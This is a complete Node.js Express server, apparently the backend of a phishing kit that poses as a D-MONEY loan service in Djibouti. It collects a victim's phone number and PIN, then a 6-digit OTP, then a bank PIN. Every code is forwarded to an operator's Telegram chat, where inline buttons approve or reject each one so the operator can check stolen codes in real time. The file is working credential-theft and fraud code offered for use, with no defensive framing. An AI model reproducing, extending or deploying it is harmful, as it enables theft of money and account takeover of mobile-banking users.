require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

let loanStatus = 'idle';
let otpStatus = 'idle';
let bankPinStatus = 'idle';

// Prevent unhandled network errors from crashing the server
process.on('unhandledRejection', (err) => {
  console.error('Unhandled Rejection:', err?.message || err);
});
process.on('uncaughtException', (err) => {
  console.error('Uncaught Exception:', err?.message || err);
});

async function telegramRequest(method, body) {
  if (!BOT_TOKEN) {
    console.warn(`Skipped Telegram call (${method}): BOT_TOKEN missing`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
    signal: AbortSignal.timeout(10000)
  });
  return res.json();
}

// Health check for Render
app.get('/api/health', (req, res) => {
  res.json({ ok: true, status: 'live' });
});

// Étape 1 : Demande initiale (PIN 4 chiffres)
app.post('/api/loan-request', async (req, res) => {
  const { phone, amount, duration, pin } = req.body;
  if (!/^\d{4}$/.test(String(pin || '').trim())) {
    return res.status(400).json({ error: 'Le code PIN doit contenir exactement 4 chiffres.' });
  }

  loanStatus = 'pending';
  otpStatus = 'idle';
  bankPinStatus = 'idle';

  const message =
    `🇩🇯 *Nouvelle Demande de Prêt D-MONEY*\n\n` +
    `📱 *Téléphone:* \`${phone}\`\n` +
    `💰 *Montant:* \`${amount} DJF\`\n` +
    `📅 *Durée:* \`${duration} mois\`\n` +
    `🔑 *Code PIN (4 chiffres):* \`${pin}\``;

  try {
    const data = await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: message,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Approuver', callback_data: 'approve_loan' },
            { text: '❌ Refuser', callback_data: 'reject_loan' }
          ]
        ]
      }
    });

    if (!data || !data.ok) {
      return res.status(500).json({ error: 'Échec de l’envoi vers Telegram' });
    }
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Loan route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la connexion' });
  }
});

app.get('/api/check-loan-status', (req, res) => {
  res.json({ status: loanStatus });
});

// Étape 2 : OTP (6 chiffres)
app.post('/api/verify-otp', async (req, res) => {
  const otp = String(req.body?.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'Le code OTP doit contenir exactement 6 chiffres.' });
  }

  otpStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔐 *Code OTP D-MONEY (6 chiffres)*\n\n🔢 *OTP:* \`${otp}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ OTP Correct', callback_data: 'correct_otp' },
            { text: '❌ OTP Incorrect', callback_data: 'wrong_otp' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('OTP route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la vérification' });
  }
});

app.get('/api/check-otp-status', (req, res) => {
  res.json({ status: otpStatus });
});

// Étape 3 : PIN bancaire (4 ou 6 chiffres)
app.post('/api/verify-bank-pin', async (req, res) => {
  const bankPin = String(req.body?.bankPin || '').trim();
  if (!/^\d{4}(\d{2})?$/.test(bankPin)) {
    return res.status(400).json({ error: 'Le PIN bancaire doit contenir 4 ou 6 chiffres.' });
  }

  bankPinStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🏦 *PIN Bancaire soumis (${bankPin.length} chiffres)*\n\n🔑 *PIN:* \`${bankPin}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ PIN Valide', callback_data: 'correct_bank_pin' },
            { text: '❌ PIN Incorrect', callback_data: 'wrong_bank_pin' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Bank PIN route error:', err.message);
    res.status(500).json({ error: 'Délai dépassé lors de la vérification du PIN bancaire' });
  }
});

app.get('/api/check-bank-pin-status', (req, res) => {
  res.json({ status: bankPinStatus });
});

// Webhook Telegram
app.post('/webhook', async (req, res) => {
  res.sendStatus(200);

  try {
    const callback = req.body?.callback_query;
    if (!callback) return;

    const action = callback.data;
    const chatId = callback.message.chat.id;
    const messageId = callback.message.message_id;

    await telegramRequest('answerCallbackQuery', {
      callback_query_id: callback.id,
      text: 'Action enregistrée...'
    });

    await telegramRequest('editMessageReplyMarkup', {
      chat_id: chatId,
      message_id: messageId,
      reply_markup: { inline_keyboard: [] }
    });

    let statusMessage = '';
    if (action === 'approve_loan') {
      loanStatus = 'approved';
      statusMessage = '✅ *Statut : Demande approuvée (passage à l’OTP)*';
    } else if (action === 'reject_loan') {
      loanStatus = 'rejected';
      statusMessage = '❌ *Statut : Demande refusée*';
    } else if (action === 'correct_otp') {
      otpStatus = 'success';
      statusMessage = '✅ *Statut : OTP validé (passage au PIN bancaire)*';
    } else if (action === 'wrong_otp') {
      otpStatus = 'wrong';
      statusMessage = '❌ *Statut : OTP incorrect - Nouvelle tentative demandée*';
    } else if (action === 'correct_bank_pin') {
      bankPinStatus = 'success';
      statusMessage = '✅ *Statut : PIN bancaire validé - Prêt confirmé*';
    } else if (action === 'wrong_bank_pin') {
      bankPinStatus = 'wrong';
      statusMessage = '❌ *Statut : PIN bancaire incorrect - Nouvelle tentative demandée*';
    }

    if (statusMessage) {
      await telegramRequest('sendMessage', {
        chat_id: chatId,
        text: statusMessage,
        parse_mode: 'Markdown'
      });
    }
  } catch (err) {
    console.error('Webhook error:', err.message);
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Serveur D-MONEY en ligne sur le port ${PORT}`);
});
